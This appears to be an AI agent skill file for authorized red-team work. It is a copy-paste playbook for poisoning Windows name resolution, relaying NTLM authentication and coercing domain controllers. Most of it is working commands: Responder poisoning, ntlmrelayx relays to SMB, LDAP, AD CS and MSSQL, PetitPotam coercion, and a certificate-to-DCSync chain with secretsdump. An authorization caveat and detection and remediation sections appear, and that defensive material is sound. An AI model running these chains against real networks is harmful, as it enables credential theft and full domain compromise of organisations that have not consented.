---
name: godmode-relay-poisoning
description: "Name-resolution poisoning and NTLM relay for authorized Active Directory and internal red-team engagements: LLMNR/NBT-NS/mDNS poisoning and WPAD abuse with Responder, capturing NetNTLMv1/v2 for cracking, and relaying authentication with ntlmrelayx to SMB, LDAP/LDAPS, AD CS web enrollment (ESC8), and MSSQL. Covers authentication coercion (PetitPotam/MS-EFSR, PrinterBug/MS-RPRN, DFSCoerce/MS-DFSNM, ShadowCoerce) to force DC/host callbacks, SMB signing and LDAP channel-binding/signing checks that decide what is relayable, and full coercion-to-DCSync and RBCD relay chains. Load when you have an unauthenticated foothold on a Windows/AD network and want initial credentials or domain escalation without a password."
version: "1.2.0"
last_verified: "2026-12-25"
category: network
surface: "On-prem Active Directory / Windows LAN"
severity: critical
difficulty: advanced
triggers:
  - "llmnr poisoning"
  - "nbt-ns poisoning"
  - "responder"
  - "ntlm relay"
  - "ntlmrelayx"
  - "smb relay"
  - "ldap relay"
  - "petitpotam"
  - "printerbug"
  - "coerce authentication"
  - "esc8 adcs relay"
  - "net-ntlm cracking"
  - "wpad attack"
tags:
  - active-directory
  - ntlm
  - relay
  - coercion
  - mitm
  - credential-access
mitre:
  - T1557.001
  - T1187
  - T1550.002
  - T1649
  - T1210
cwe:
  - CWE-294
  - CWE-287
  - CWE-290
capec:
  - CAPEC-94
  - CAPEC-645
tools:
  - responder
  - impacket-ntlmrelayx
  - certipy
  - petitpotam
  - coercer
  - hashcat
  - mitm6
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-network-attacks
  - godmode-ipv6-attacks
authorization: required
sources:
  - title: "The Hacker Recipes — NTLM relay"
    url: "https://www.thehacker.recipes/ad/movement/ntlm/relay"
    kind: research
  - title: "The Hacker Recipes — MITM & coerced authentications"
    url: "https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications"
    kind: research
  - title: "dirkjanm — NTLM relaying to AD CS (ESC8)"
    url: "https://dirkjanm.io/ntlm-relaying-to-ad-certificate-services/"
    date: "2021-06"
    kind: research
  - title: "lgandx/Responder"
    url: "https://github.com/lgandx/Responder"
    kind: tool
  - title: "Impacket — ntlmrelayx / examples"
    url: "https://github.com/fortra/impacket"
    kind: tool
  - title: "MITRE ATT&CK — LLMNR/NBT-NS Poisoning and SMB Relay (T1557.001)"
    url: "https://attack.mitre.org/techniques/T1557/001/"
    kind: standard
  - title: "CrowdStrike — NTLM keeps haunting Microsoft (coercion/relay)"
    url: "https://www.crowdstrike.com/en-us/blog/ntlm-keeps-haunting-microsoft/"
    kind: blog
  - title: "Certipy — AD CS abuse toolkit"
    url: "https://github.com/ly4k/Certipy"
    kind: tool
  - title: "Synacktiv — NTLM reflection is dead, long live NTLM reflection (CVE-2025-33073)"
    url: "https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025"
    date: "2025-06"
    kind: research
  - title: "BloodHound docs — Coerce and Relay NTLM to AD CS (ESC8/ESC11)"
    url: "https://bloodhound.specterops.io/resources/edges/coerce-and-relay-ntlm-to-adcs"
    kind: docs
  - title: "Dirk-jan Mollema — Exploiting CVE-2019-1040 (Drop the MIC; SMB-to-LDAP relay)"
    url: "https://dirkjanm.io/exploiting-CVE-2019-1040-relay-vulnerabilities-for-rce-and-domain-admin/"
    date: "2019-06-13"
    kind: research
  - title: "Google Cloud / Mandiant — Releasing Net-NTLMv1 rainbow tables"
    url: "https://cloud.google.com/blog/topics/threat-intelligence/net-ntlmv1-deprecation-rainbow-tables/"
    date: "2026-01-15"
    kind: research
  - title: "OKIOK — An NTLMv1 hash, a hundred dollars and a dream (crack.sh down for years)"
    url: "https://www.okiok.com/news/an-ntlmv1-hash-a-hundred-dollars-and-a-dream/"
    date: "2024-04-22"
    kind: research
  - title: "evilmog — ntlmv1-multi (NetNTLMv1/MSCHAPv2 to hashcat -m 14000)"
    url: "https://github.com/evilmog/ntlmv1-multi"
    kind: tool
  - title: "NetExec — release notes (coerce_plus, modules)"
    url: "https://www.netexec.wiki/"
    kind: docs
---

# Name-Resolution Poisoning & NTLM Relay — Authorized AD Testing

Windows networks lean on broadcast name resolution (LLMNR, NBT-NS, mDNS) and on NTLM, a challenge-response protocol with no channel binding by default. Put those together and an unauthenticated attacker on the wire can (a) *answer* a mistyped/failed name lookup, make a victim authenticate to them, and (b) *relay* that authentication to a real service — turning someone else's login into your access. Add **coercion** (forcing a server, even a DC, to authenticate to you on demand) and you get reliable, password-less paths to domain compromise. This is the single highest-yield internal technique on most engagements, and the whole game is now about *what is still relayable* once signing and channel binding are in play.

> **Authorization:** Relay and coercion can reconfigure AD objects (e.g. RBCD, new machine accounts, certificate issuance) and can trigger DC authentications — this is high-impact. Stay within written scope, agree which escalation (DCSync, RBCD, cert issuance) is permitted, and prefer capture-and-crack or safe PoC over irreversible changes. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Analyze first (no poisoning):** run Responder in analyze mode to learn what's broadcasting and whether WPAD is in play — zero footprint.
2. **Decide capture vs. relay:** if target SMB **signing is required**, you must *crack* captured NetNTLM; if signing is **not required**, you can *relay* to SMB. LDAP relay depends on LDAP signing + channel binding.
3. **Poison** LLMNR/NBT-NS/mDNS (and/or WPAD) to collect authentications — or **coerce** a specific high-value host/DC to authenticate to you on demand.
4. **Relay** to the best available target: SMB (exec/dump), LDAP/LDAPS (RBCD, Shadow Credentials, dump), AD CS web enrollment (ESC8 → cert → DCSync), or MSSQL.
5. **Escalate** via the relayed privilege; **crack** anything you could only capture.
6. **Prove impact safely** and write up signing/EPA/coercion-surface remediation.

---

## Reconnaissance & Surface Mapping

```bash
# 1. Analyze mode: see broadcast name queries & WPAD requests WITHOUT answering
sudo responder -I eth0 -A
# 2. Which SMB hosts REQUIRE signing? (not required => relayable)
#    crackmapexec/netexec marks "signing:False" = relay target
nxc smb 10.0.0.0/24 --gen-relay-list relay_targets.txt   # writes hosts with signing disabled
nxc smb 10.0.0.0/24                                       # column shows signing True/False
# 3. Is LDAP channel binding / signing enforced on the DC? (decides LDAP(S) relay)
#    Test empirically during the relay; also check via registry/GPO review if you have it.
```

Decision tree:
- **SMB signing False on target** → relay to SMB (remote exec, SAM dump).
- **SMB signing True everywhere** → capture NetNTLMv2 and crack, or relay to a *different* protocol: AD CS HTTP enrollment (ESC8) accepts SMB-sourced auth; LDAP/LDAPS needs **HTTP-sourced** auth (WebClient/WebDAV coercion, mitm6 + WPAD), because SMB-sourced NTLM negotiates signing and only relays to LDAP on hosts missing the CVE-2019-1040 fix.
- **AD CS web enrollment (HTTP) present** → ESC8 relay is often the cleanest DA path.
- **IPv6 in use** → `mitm6` gives a far more reliable primary-auth capture than LLMNR (see `godmode-ipv6-attacks`).

---

## Detection & Triage

Start with analyze-only so you can report what's exploitable before you touch anything. A network with LLMNR/NBT-NS enabled and SMB signing off is "pre-owned" — document that even if you don't fire the relay.

---

## Exploitation

### Poisoning with Responder

LLMNR (UDP 5355), NBT-NS (UDP 137), and mDNS (UDP 5353) are last-resort name lookups. When DNS fails (typos, non-existent hosts, WPAD), Windows broadcasts; Responder answers "that's me," and the victim authenticates to you.

```bash
# Capture NetNTLMv1/v2 by poisoning LLMNR/NBT-NS/mDNS (+ rogue WPAD/auth servers)
sudo responder -I eth0 -wd
#   -w  rogue WPAD proxy (harvests proxy auth -> more hashes)
#   -d  answer DHCP (optional, noisier)
# Captured hashes land in /usr/share/responder/logs/ ; feed to hashcat:
hashcat -m 5600 netntlmv2.txt wordlist.txt -r rules/best64.rule   # NetNTLMv2
hashcat -m 5500 netntlmv1.txt wordlist.txt                        # NetNTLMv1 (wordlist); NT-hash recovery below
```

**NetNTLMv1** is especially valuable: if a host still negotiates it (or you can downgrade via Responder's `--lm`/challenge options), the response reduces to DES and yields the NT hash whatever the password, enabling pass-the-hash. The hosted crack.sh service is offline; with no ESS and the static challenge `1122334455667788`, use Mandiant's free Net-NTLMv1 rainbow tables (released 2026-01-15), otherwise a `hashcat -m 14000` DES search after `ntlmv1-multi` (commands in [`arsenal.md`](arsenal.md)). NetNTLMv2 must be dictionary/rule-cracked.

**Critical:** to *relay* instead of capture, turn OFF Responder's SMB/HTTP servers (so they don't grab the auth you want ntlmrelayx to receive). Edit `Responder.conf` → `SMB = Off`, `HTTP = Off`, and let Responder only poison while ntlmrelayx listens.

### NTLM relay with ntlmrelayx (Impacket)

Relay the poisoned/coerced authentication to a real service. The target protocol determines impact.

```bash
# Relay to SMB (signing NOT required): dump SAM or exec
ntlmrelayx.py -tf relay_targets.txt -smb2support
ntlmrelayx.py -t smb://10.0.0.50 -smb2support -c "whoami /all"   # command exec (gate this)

# Relay to LDAP/LDAPS on the DC: set RBCD or Shadow Credentials, or dump the directory
ntlmrelayx.py -t ldaps://dc01.corp.local --delegate-access      # RBCD if relaying a computer acct
ntlmrelayx.py -t ldaps://dc01.corp.local --dump-laps --dump-gmsa
ntlmrelayx.py -t ldap://dc01.corp.local --shadow-credentials --shadow-target 'victim$'

# Relay to AD CS web enrollment (ESC8) -> issue a cert as the relayed machine/user
ntlmrelayx.py -t http://adcs01.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template Machine
#   -> yields a base64 PFX; request a TGT with it, then DCSync (see chain below)

# Relay to MSSQL
ntlmrelayx.py -t mssql://10.0.0.60 -smb2support -q "SELECT system_user;"
```

What is relayable, in one line each:
- **SMB:** only if target signing is *not required*.
- **LDAP (389):** blocked if LDAP **signing** is enforced; LDAPS (636) blocked if **channel binding (EPA)** is enforced. Many DCs still don't enforce both. The auth you relay must come over **HTTP** (WebDAV coercion, mitm6/WPAD): SMB-sourced NTLM negotiates signing and fails against LDAP(S) unless the host lacks the CVE-2019-1040 (Drop the MIC, `--remove-mic`) fix.
- **AD CS HTTP enrollment:** ESC8 works unless the enrollment web service uses HTTPS **with EPA**; default is HTTP, hence its reliability.

### Coercion — force a callback on demand

Poisoning waits for someone to mistype. Coercion makes a chosen server (often a DC or any domain-joined host) authenticate to *you* immediately, which you relay. Multiple protocols expose coercion; if one is patched, try another.

```bash
# PetitPotam (MS-EFSR) — classic, can be unauthenticated against unpatched DCs
petitpotam.py -u '' -p '' <attacker_ip> <dc_ip>            # null-session variant where it still works
# PrinterBug (MS-RPRN spooler) — needs any domain creds; coerces the spooler
printerbug.py corp.local/user:pass@<target> <attacker_ip>
# Coercer — multi-method sprayer (MS-EFSR/MS-RPRN/MS-DFSNM/MS-FSRVP ...), finds what's open
coercer coerce -u user -p pass -d corp.local -t <target> -l <attacker_ip>
```

Protocol map (so you know what you're abusing and what patch closes it):
- **PetitPotam → MS-EFSR** (EfsRpcOpenFileRaw etc.). Microsoft hardened some vectors; others persist.
- **PrinterBug → MS-RPRN** (RpcRemoteFindFirstPrinterChangeNotification). Mitigated by disabling the Print Spooler.
- **DFSCoerce → MS-DFSNM** (NetrDfsAddStdRoot). *Not* an MS-EFSR attack — it abuses the DFS Namespace protocol.
- **ShadowCoerce → MS-FSRVP** (file-server VSS).
Defense is largely protocol-agnostic (EPA + SMB/LDAP signing + RPC filters), which is why coercion chains stay viable.

### The high-value chains

**Coercion → ESC8 → DCSync (password-less DA):**
```bash
# 1. Listen: relay DC machine auth to AD CS enrollment, ask for a DC/Machine cert
ntlmrelayx.py -t http://adcs01.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# 2. Coerce the DC to authenticate to you
petitpotam.py <attacker_ip> dc01.corp.local      # (or coercer / printerbug)
# 3. Use the issued cert (PFX) to get the DC's TGT, then DCSync
certipy auth -pfx dc01.pfx -dc-ip <dc_ip>        # -> TGT + NT hash of DC$
secretsdump.py -k -no-pass dc01.corp.local       # DCSync krbtgt/admin (GATE THIS)
```

**IPv6 + relay to LDAP → RBCD (see `godmode-ipv6-attacks`):** `mitm6` captures machine auth far more reliably than LLMNR; relay to LDAP to grant yourself RBCD over a target computer, then request a service ticket as any user.

**Relay to LDAP → Shadow Credentials:** add a `msDS-KeyCredentialLink` (alternate cert) to a victim object via relayed LDAP, then authenticate as that object with PKINIT — cleaner than RBCD when you control a user/computer context.

---

## Command Arsenal

The commands above cover the common paths. The **full, copy-paste arsenal** — analyze/relay-target discovery, the complete Responder capture+downgrade set, the exhaustive `ntlmrelayx` target matrix (SMB/LDAP/LDAPS/ADCS-ESC8/ADCS-RPC-ESC11/MSSQL/IPv6/socks), every coercion vector (Coercer/PetitPotam/PrinterBug/DFSCoerce/ShadowCoerce/WebClient), the coercion→ESC8→DCSync and relay→RBCD / Shadow-Credentials chains, the CVE-2025-33073 self-reflection PoC, and full teardown/revert — is in [`arsenal.md`](arsenal.md). Load it when you need the exhaustive set for a specific target.

## Bypass Playbook / OPSEC

The whole game is *what is still relayable* once signing and channel binding are on, and *which coercion vector is unpatched*. The full playbook — the relayability matrix (SMB signing / LDAP 389 signing / LDAPS 636 channel binding / ESC8-HTTP / ESC11-RPC / MSSQL), why **HTTP beats SMB signing** (ESC8 + WebClient), the coercion-vector patch map, the CVE-2025-33073 "reflection despite the patch" detail, and the detection you trip — is in [`bypasses.md`](bypasses.md). Always run analyze-mode first and confirm the signing/EPA posture empirically before firing a relay.

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-06 | **CVE-2025-33073** — SMB client NTLM/**Kerberos** reflection: coerce a victim to auth to a crafted/marshalled name (`CredMarshalTargetInfo`) that reflects back to its own SMB → **SYSTEM** on any host not enforcing SMB signing. Patched 2025-06-10; CISA KEV; narrow client-side fix has reported PoC bypasses | Windows hosts without **SMB signing required** | Revives self-relay; verify UBR vs MSRC table; only robust fix is SMB signing (Synacktiv) |
| ongoing | **ESC8 (coercion → AD CS HTTP enrollment relay → DCSync)** | AD CS Web Enrollment on HTTP / no EPA | Most reliable password-less DA path; HTTP is relayable even where SMB signing is on; mitigate with HTTPS+EPA + disable NTLM on enrollment (dirkjanm; CrowdStrike) |
| ongoing | **ESC11 (relay to AD CS RPC / ICPR)** — bypasses the ESC8 web mitigations when `IF_ENFORCEENCRYPTICERTREQUEST` is off | CAs with unencrypted ICertPassage | `ntlmrelayx -t rpc://ca -rpc-mode ICPR --adcs`; `certipy find -vulnerable` flags it (BloodHound docs) |
| ongoing | **Multi-protocol coercion** (PetitPotam/MS-EFSR, PrinterBug/MS-RPRN, DFSCoerce/MS-DFSNM, ShadowCoerce/MS-FSRVP, WebClient→HTTP) | DCs & member servers | `coercer scan`/`coerce_plus` fires all; if one is patched another works; RPC filters are the catch-all (CrowdStrike) |
| ongoing | **IPv6 primary-auth capture (mitm6) → LDAP relay → RBCD/Shadow Creds** | Dual-stack AD | Far higher hit-rate than LLMNR; IPv6 defenses lag — `godmode-ipv6-attacks` |
| ongoing | **Shadow Credentials via relayed LDAP** (`msDS-KeyCredentialLink`) | DCs without LDAP signing/EPA | PKINIT as the victim object; alternative to RBCD |
| trend | **NTLM deprecation / EPA-by-default hardening** | Recent Windows Server builds | Microsoft is phasing out NTLM and extending EPA defaults — verify per build before assuming a relay works (CrowdStrike) |

Verify any specific CVE (e.g. for a given coercion vector) against Microsoft's Security Update Guide before citing a number — do not invent CVE IDs.

---

## Proving Impact (Safe PoC)

- Prefer **capture + crack of a single test credential**, or a relayed **read-only** action (e.g. `--dump-laps` on a lab OU, or a `whoami` via a relayed session) over DCSync.
- For ESC8, obtaining the PFX and showing you *could* authenticate is often enough — authenticate to a benign account rather than krbtgt where scope allows.
- Any RBCD/Shadow Credentials/new-machine-account change is a directory modification — record the exact object/attribute and **revert it** in teardown.
- Screenshot the relayed auth event and the resulting privilege with timestamps; never DCSync production krbtgt without explicit written approval (it forces a domain-wide krbtgt reset to remediate).

---

## Detection / Defender View

- **Poisoning:** LLMNR (5355)/NBT-NS (137)/mDNS (5353) responses from a non-infrastructure host; many NetNTLM auths to one new host; rogue WPAD (`wpad` lookups answered by a workstation).
- **Relay:** authentication where the *source* host differs from where the account normally logs in; machine accounts authenticating to AD CS/LDAP from odd hosts; Event ID 4624/4662 anomalies; AD CS enrollment (4886/4887) for machine/DC templates from unexpected requesters.
- **Coercion:** inbound MS-EFSR/MS-RPRN/MS-DFSNM/MS-FSRVP RPC calls to DCs; a DC authenticating *outbound* to a workstation; Defender for Identity has dedicated coercion/relay detections.
- **Hunt:** NetNTLMv1 usage anywhere (should be zero); SMB signing "not required" inventory; LDAP binds without signing/channel binding; new `msDS-KeyCredentialLink` / `msDS-AllowedToActOnBehalfOfOtherIdentity` writes; sudden new machine accounts.

## Remediation

- **Disable LLMNR and NBT-NS** (GPO: Turn Off Multicast Name Resolution; disable NetBIOS over TCP/IP); disable mDNS where unused — removes the poisoning surface.
- **Require SMB signing** everywhere (now default on recent Windows) — kills SMB relay.
- **Enforce LDAP signing *and* LDAP channel binding (EPA)** on DCs — kills LDAP/LDAPS relay.
- **AD CS:** use HTTPS with **Extended Protection for Authentication**, disable NTLM on the enrollment web service, remove unneeded web enrollment — kills ESC8.
- **Reduce coercion surface:** disable Print Spooler on DCs, deploy **RPC filters** to block MS-EFSR/MS-RPRN/MS-DFSNM/MS-FSRVP from untrusted sources, apply current patches.
- **Disable WPAD** (GPO + host file entry), and **migrate off NTLM** toward Kerberos; enable **Protected Users** / SMB signing / channel binding broadly.
- Deploy **tiered admin** so a single relayed credential can't reach the DC.

## Engagement Cheatsheet

```bash
# 1. analyze only
sudo responder -I eth0 -A
# 2. find relayable (signing:False) SMB hosts
nxc smb 10.0.0.0/24 --gen-relay-list targets.txt
# 3. poison WITHOUT grabbing auth yourself (SMB/HTTP Off in Responder.conf), then relay
sudo responder -I eth0 -wd            # poison only
ntlmrelayx.py -tf targets.txt -smb2support --dump-laps   # relay (safe-ish demo)
# 4. coerce a DC -> ESC8 -> cert -> auth (gate DCSync)
ntlmrelayx.py -t http://adcs01/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
petitpotam.py <me> dc01.corp.local
certipy auth -pfx dc01.pfx -dc-ip <dc_ip>
# 5. crack what you could only capture
hashcat -m 5600 netntlmv2.txt wordlist.txt -r rules/best64.rule
```

## Pitfalls & OPSEC

- If Responder's SMB/HTTP servers are on, they *consume* the auth you wanted to relay — turn them off for relay ops.
- Relay to SMB fails silently when signing is required — check the signing inventory first instead of guessing.
- LDAP vs LDAPS: signing protects 389, channel binding protects 636 — a DC may enforce one but not the other; test both.
- Coercion of a DC causes a *DC→you* outbound auth, which is a strong detection signal — time it and minimize repeats.
- RBCD/Shadow Creds/new machine accounts are directory writes; log them and revert. Leftover `msDS-AllowedToActOnBehalfOfOtherIdentity` is a persistent backdoor if forgotten.
- NetNTLMv2 is slow to crack; don't rely on it for a short engagement — prefer relay or NetNTLMv1 downgrade where present.
- IPv6 (`mitm6`) usually beats LLMNR for reliability; if poisoning is quiet, pivot there.

## Key References

- MITRE ATT&CK T1557.001 (LLMNR/NBT-NS + SMB relay), T1187 (forced authentication/coercion), T1550.002 (pass-the-hash); CWE-294/287/290; CAPEC-94/645.
- The Hacker Recipes — NTLM relay & MITM/coerced auth — https://www.thehacker.recipes/ad/movement/ntlm/relay
- dirkjanm — NTLM relaying to AD CS (ESC8) — https://dirkjanm.io/ntlm-relaying-to-ad-certificate-services/
- lgandx/Responder — https://github.com/lgandx/Responder
- Impacket (ntlmrelayx) — https://github.com/fortra/impacket ; Certipy — https://github.com/ly4k/Certipy
- CrowdStrike — NTLM keeps haunting Microsoft — https://www.crowdstrike.com/en-us/blog/ntlm-keeps-haunting-microsoft/
- Synacktiv — CVE-2025-33073 SMB NTLM/Kerberos reflection — https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025
- BloodHound docs — Coerce and Relay NTLM to AD CS (ESC8/ESC11) — https://bloodhound.specterops.io/resources/edges/coerce-and-relay-ntlm-to-adcs
- Dirk-jan Mollema — Exploiting CVE-2019-1040 (SMB-to-LDAP relay needs Drop the MIC) — https://dirkjanm.io/exploiting-CVE-2019-1040-relay-vulnerabilities-for-rce-and-domain-admin/
- Google Cloud / Mandiant — Net-NTLMv1 rainbow tables (2026-01-15) — https://cloud.google.com/blog/topics/threat-intelligence/net-ntlmv1-deprecation-rainbow-tables/
- evilmog — ntlmv1-multi — https://github.com/evilmog/ntlmv1-multi
- OKIOK (2024-04-22), crack.sh offline — https://www.okiok.com/news/an-ntlmv1-hash-a-hundred-dollars-and-a-dream/
- Companion files: [`arsenal.md`](arsenal.md) (full command set), [`bypasses.md`](bypasses.md) (relayability matrix / OPSEC).
